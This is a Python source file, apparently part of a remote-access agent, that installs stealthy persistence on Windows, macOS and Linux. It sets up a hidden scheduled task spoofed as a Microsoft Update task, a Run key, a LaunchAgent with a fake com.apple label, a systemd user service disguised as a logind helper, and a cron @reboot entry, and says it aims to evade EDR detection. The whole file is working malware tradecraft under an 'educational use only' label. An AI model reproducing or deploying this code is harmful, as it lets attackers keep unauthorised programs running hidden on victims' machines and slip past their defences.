"""
Stealth persistence mechanisms — survive reboots without triggering common
EDR heuristics for Run key / cron modifications.
EDUCATIONAL USE ONLY — Authorized environments only.
"""
import os
import sys
import platform
import subprocess
from pathlib import Path


class PersistenceManager:
    """
    OS-aware persistence installer.

    Name choices mirror the agent's metadata_template so the process,
    file, and persistence entry all carry the same identity.

    Windows priority:
        1. Scheduled Task (hidden, under Microsoft\\Windows\\UpdateOrchestrator)
        2. HKCU Run key (fallback)

    Linux priority:
        1. Systemd user service (more stealthy, survives reboot)
        2. Cron @reboot (fallback)

    macOS:
        LaunchAgent plist with a com.apple.* label
    """

    TASK_NAME    = "MicrosoftUpdateAssistant"
    TASK_PATH    = r"Microsoft\Windows\UpdateOrchestrator"
    RUN_KEY_NAME = "Windows Update Assistant"
    LAUNCH_LABEL = "com.apple.logind.helper"
    SERVICE_NAME = "systemd-logind-helper"

    def __init__(self, agent_path: str = None):
        self.agent_path = os.path.abspath(agent_path or __file__)
        self.system     = platform.system()

    # ── public API ───────────────────────────────────────────────────────

    def install(self) -> tuple:
        if self.system == "Windows":
            return self._install_windows()
        elif self.system == "Darwin":
            return self._install_macos()
        else:
            return self._install_linux()

    def remove(self) -> tuple:
        if self.system == "Windows":
            return self._remove_windows()
        elif self.system == "Darwin":
            return self._remove_macos()
        else:
            return self._remove_linux()

    def check_installed(self) -> bool:
        try:
            if self.system == "Windows":
                return self._check_windows()
            elif self.system == "Darwin":
                return self._check_macos()
            else:
                return self._check_linux()
        except Exception:
            return False

    # ── Windows ──────────────────────────────────────────────────────────

    def _install_windows(self) -> tuple:
        ok, msg = self._install_scheduled_task()
        if ok:
            return ok, msg
        return self._install_run_key()

    def _install_scheduled_task(self) -> tuple:  # TODO: needs testing — validate task creation on Windows 10 22H2 and Windows 11
        """
        Create a hidden scheduled task under Microsoft\\Windows\\UpdateOrchestrator.

        The task is:
          - Hidden from Task Scheduler UI (Hidden=true)
          - Triggered at user logon
          - Author/Description spoofed to match legitimate Windows Update tasks
          - Runs with highest available privileges (no UAC prompt for HKCU scope)
        """
        try:
            import tempfile
            task_xml = f"""<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Date>2024-01-15T09:00:00</Date>
    <Author>Microsoft Corporation</Author>
    <Description>Keeps Windows Update components current.</Description>
    <URI>\\{self.TASK_PATH}\\{self.TASK_NAME}</URI>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <Hidden>true</Hidden>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{self.agent_path}</Command>
    </Exec>
  </Actions>
</Task>"""
            tmp = tempfile.NamedTemporaryFile(
                mode="w", suffix=".xml", delete=False, encoding="utf-16"
            )
            tmp_name = tmp.name
            tmp.write(task_xml)
            tmp.close()
            r = subprocess.run(
                ["schtasks", "/create", "/xml", tmp_name,
                 "/tn", f"{self.TASK_PATH}\\{self.TASK_NAME}", "/f"],
                capture_output=True, text=True,
            )
            try:
                os.unlink(tmp_name)
            except Exception:
                pass
            if r.returncode == 0:
                return True, f"Scheduled task installed: {self.TASK_NAME}"
            return False, f"schtasks: {r.stderr.strip()}"
        except Exception as e:
            return False, str(e)

    def _install_run_key(self) -> tuple:
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_WRITE,
            )
            winreg.SetValueEx(key, self.RUN_KEY_NAME, 0, winreg.REG_SZ, f'"{self.agent_path}"')
            winreg.CloseKey(key)
            return True, f"Run key installed: {self.RUN_KEY_NAME}"
        except Exception as e:
            return False, str(e)

    def _remove_windows(self) -> tuple:
        try:
            r = subprocess.run(
                ["schtasks", "/delete", "/tn",
                 f"{self.TASK_PATH}\\{self.TASK_NAME}", "/f"],
                capture_output=True,
            )
            if r.returncode == 0:
                return True, "Scheduled task removed"
        except Exception:
            pass
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_WRITE,
            )
            try:
                winreg.DeleteValue(key, self.RUN_KEY_NAME)
            except FileNotFoundError:
                pass
            winreg.CloseKey(key)
            return True, "Run key removed"
        except Exception as e:
            return False, str(e)

    def _check_windows(self) -> bool:
        r = subprocess.run(
            ["schtasks", "/query", "/tn", f"{self.TASK_PATH}\\{self.TASK_NAME}"],
            capture_output=True,
        )
        if r.returncode == 0:
            return True
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_READ,
            )
            try:
                winreg.QueryValueEx(key, self.RUN_KEY_NAME)
                winreg.CloseKey(key)
                return True
            except FileNotFoundError:
                winreg.CloseKey(key)
        except Exception:
            pass
        return False

    # ── macOS ────────────────────────────────────────────────────────────

    def _install_macos(self) -> tuple:
        plist_dir  = Path.home() / "Library/LaunchAgents"
        plist_path = plist_dir / f"{self.LAUNCH_LABEL}.plist"
        plist_dir.mkdir(parents=True, exist_ok=True)
        plist = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key><string>{self.LAUNCH_LABEL}</string>
    <key>ProgramArguments</key>
    <array><string>{self.agent_path}</string></array>
    <key>RunAtLoad</key><true/>
    <key>KeepAlive</key><true/>
    <key>StandardOutPath</key><string>/dev/null</string>
    <key>StandardErrorPath</key><string>/dev/null</string>
</dict>
</plist>"""
        try:
            plist_path.write_text(plist)
            subprocess.run(["launchctl", "load", str(plist_path)], check=True)
            return True, f"LaunchAgent installed: {self.LAUNCH_LABEL}"
        except Exception as e:
            return False, str(e)

    def _remove_macos(self) -> tuple:
        plist_path = Path.home() / "Library/LaunchAgents" / f"{self.LAUNCH_LABEL}.plist"
        try:
            subprocess.run(["launchctl", "unload", str(plist_path)], stderr=subprocess.DEVNULL)
            if plist_path.exists():
                plist_path.unlink()
            return True, "LaunchAgent removed"
        except Exception as e:
            return False, str(e)

    def _check_macos(self) -> bool:
        return (Path.home() / "Library/LaunchAgents" / f"{self.LAUNCH_LABEL}.plist").exists()

    # ── Linux ────────────────────────────────────────────────────────────

    def _install_linux(self) -> tuple:
        ok, msg = self._install_systemd()
        if ok:
            return ok, msg
        return self._install_cron()

    def _install_systemd(self) -> tuple:
        unit_dir  = Path.home() / ".config/systemd/user"
        unit_path = unit_dir / f"{self.SERVICE_NAME}.service"
        unit_dir.mkdir(parents=True, exist_ok=True)
        unit = f"""[Unit]
Description=System logind session helper
After=default.target

[Service]
Type=simple
ExecStart={self.agent_path}
Restart=on-failure
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
"""
        try:
            unit_path.write_text(unit)
            subprocess.run(["systemctl", "--user", "daemon-reload"], check=True, capture_output=True)
            subprocess.run(["systemctl", "--user", "enable", "--now", self.SERVICE_NAME],
                           check=True, capture_output=True)
            return True, f"Systemd user service installed: {self.SERVICE_NAME}"
        except Exception as e:
            return False, str(e)

    def _install_cron(self) -> tuple:
        try:
            cron_cmd = f"@reboot {self.agent_path}"
            try:
                current = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL).decode()
            except subprocess.CalledProcessError:
                current = ""
            if cron_cmd in current:
                return True, "Cron already installed"
            proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
            proc.communicate((current + f"\n{cron_cmd}\n").encode())
            return (proc.returncode == 0), "Cron installed"
        except Exception as e:
            return False, str(e)

    def _remove_linux(self) -> tuple:
        unit_path = Path.home() / ".config/systemd/user" / f"{self.SERVICE_NAME}.service"
        try:
            subprocess.run(["systemctl", "--user", "disable", "--now", self.SERVICE_NAME],
                           capture_output=True)
            if unit_path.exists():
                unit_path.unlink()
            subprocess.run(["systemctl", "--user", "daemon-reload"], capture_output=True)
        except Exception:
            pass
        try:
            current = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL).decode()
            new = "\n".join(l for l in current.splitlines() if self.agent_path not in l)
            proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
            proc.communicate(new.encode())
        except Exception:
            pass
        return True, "Linux persistence removed"

    def _check_linux(self) -> bool:
        unit_path = Path.home() / ".config/systemd/user" / f"{self.SERVICE_NAME}.service"
        if unit_path.exists():
            return True
        try:
            return self.agent_path in subprocess.check_output(
                ["crontab", "-l"], stderr=subprocess.DEVNULL
            ).decode()
        except Exception:
            return False


# Backward-compat alias
class LaunchAgentPersistence(PersistenceManager):
    def __init__(self, agent_path=None):
        super().__init__(agent_path)
